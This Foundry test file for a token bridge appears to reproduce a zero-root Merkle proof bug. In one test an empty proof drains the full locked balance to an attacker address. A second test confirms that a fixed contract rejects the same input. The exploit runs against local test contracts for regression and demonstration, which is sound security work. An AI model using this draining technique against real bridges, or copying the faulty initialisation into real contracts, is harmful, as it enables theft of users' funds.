// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
import "../src/Token.sol";
import "../src/Bridge.sol";
import "../src/BridgeFixed.sol";

contract BridgeTest is Test {
    Token token; Bridge bridge; BridgeFixed fixed_;
    address attacker=address(0xBAD);
    uint constant TVL=190_000_000e18;
    function setUp() public {
        token=new Token();
        bridge=new Bridge(address(token));
        fixed_=new BridgeFixed(address(token));
        token.mint(address(bridge),TVL);
        token.mint(address(fixed_),TVL);
        bridge.faultyInit();
    }
    function testZeroRootDrain() public {
        bytes memory m=abi.encode(attacker,TVL);
        bytes32[] memory p=new bytes32[](0);   // empty proof -> zero root -> "acceptable"
        console2.log("Bridge TVL before:",token.balanceOf(address(bridge))/1e18);
        bridge.process(m,p);
        console2.log("Bridge TVL after:",token.balanceOf(address(bridge))/1e18);
        console2.log("Attacker holds:",token.balanceOf(attacker)/1e18);
        assertEq(token.balanceOf(address(bridge)),0);
        assertEq(token.balanceOf(attacker),TVL);
    }
    function testFixedRejectsZeroRoot() public {
        bytes memory m=abi.encode(attacker,TVL);
        bytes32[] memory p=new bytes32[](0);
        vm.expectRevert();
        fixed_.process(m,p);
    }
}
